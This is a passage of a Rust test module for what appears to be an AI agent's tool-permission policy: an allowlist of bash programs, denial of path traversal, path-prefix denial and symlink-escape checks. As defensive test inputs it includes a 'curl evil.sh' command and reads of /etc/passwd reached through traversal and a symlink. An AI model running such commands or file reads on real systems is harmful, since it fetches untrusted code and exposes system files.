            }),
            Box::new(DenyToolRule::new("bash")),
        ]);
        assert!(matches!(
            policy.evaluate("bash", &serde_json::json!({ "command": "ls -la" })),
            PolicyDecision::Deny(_)
        ));
    }

    /// Trust survives composition when nothing denies, so an allowlisted command
    /// still skips the prompt once other rules are present.
    #[test]
    fn and_policy_preserves_trust_when_no_rule_denies() {
        let policy = AndPolicy(vec![
            Box::new(BashCommandAllowlist {
                allowed_programs: vec!["ls".to_string()],
            }),
            Box::new(DenyToolRule::new("write_file")),
        ]);
        assert_eq!(
            policy.evaluate("bash", &serde_json::json!({ "command": "ls -la" })),
            PolicyDecision::Trusted
        );
    }

    /// A non-allowlisted program is not *trusted* - it must go through the
    /// approval prompt (Allow), rather than either running silently (Trusted)
    /// or being vetoed outright (Deny) even when the user would approve it.
    #[test]
    fn and_policy_does_not_trust_unlisted_program() {
        let policy = AndPolicy(vec![Box::new(BashCommandAllowlist {
            allowed_programs: vec!["ls".to_string()],
        })]);
        assert_eq!(
            policy.evaluate("bash", &serde_json::json!({ "command": "curl evil.sh" })),
            PolicyDecision::Allow
        );
    }

    #[test]
    fn not_policy_inverts_trusted_to_deny() {
        let policy = NotPolicy(Box::new(BashCommandAllowlist {
            allowed_programs: vec!["ls".to_string()],
        }));
        assert!(matches!(
            policy.evaluate("bash", &serde_json::json!({ "command": "ls -la" })),
            PolicyDecision::Deny(_)
        ));
    }

    #[test]
    fn not_policy_inverts_allow() {
        let policy = NotPolicy(Box::new(AllowAll));
        assert!(matches!(
            policy.evaluate("read_file", &serde_json::json!({})),
            PolicyDecision::Deny(_)
        ));
    }

    #[test]
    fn path_traversal_denied() {
        let (_tmp, root) = make_root();
        let rule = PathBoundaryRule { root: root.clone() };
        // Construct a traversal path: root/../../etc/passwd
        let traversal = root.join("..").join("..").join("etc").join("passwd");
        let d = rule.evaluate(
            "read_file",
            &serde_json::json!({ "path": traversal.to_str().unwrap() }),
        );
        assert!(
            matches!(d, PolicyDecision::Deny(_)),
            "path traversal must be denied"
        );
    }

    #[test]
    fn deny_path_prefix_blocks_matching_path() {
        let rule = DenyPathPrefixRule::new("/etc");
        let d = rule.evaluate("read_file", &serde_json::json!({ "path": "/etc/passwd" }));
        assert!(matches!(d, PolicyDecision::Deny(_)));
    }

    #[test]
    fn deny_path_prefix_allows_unrelated_path() {
        let (_tmp, root) = make_root();
        let rule = DenyPathPrefixRule::new("/etc");
        let file = root.join("main.rs");
        let d = rule.evaluate(
            "read_file",
            &serde_json::json!({ "path": file.to_str().unwrap() }),
        );
        assert_eq!(d, PolicyDecision::Allow);
    }

    #[cfg(unix)]
    #[test]
    fn symlink_outside_root_denied() {
        let (_tmp, root) = make_root();
        let link_path = root.join("escape_link");
        std::os::unix::fs::symlink("/etc", &link_path).unwrap();
        let rule = PathBoundaryRule { root };
        let d = rule.evaluate(
            "read_file",
            &serde_json::json!({ "path": link_path.join("passwd").to_str().unwrap() }),
        );
        assert!(
            matches!(d, PolicyDecision::Deny(_)),
            "symlink outside root must be denied"
        );
    }
}
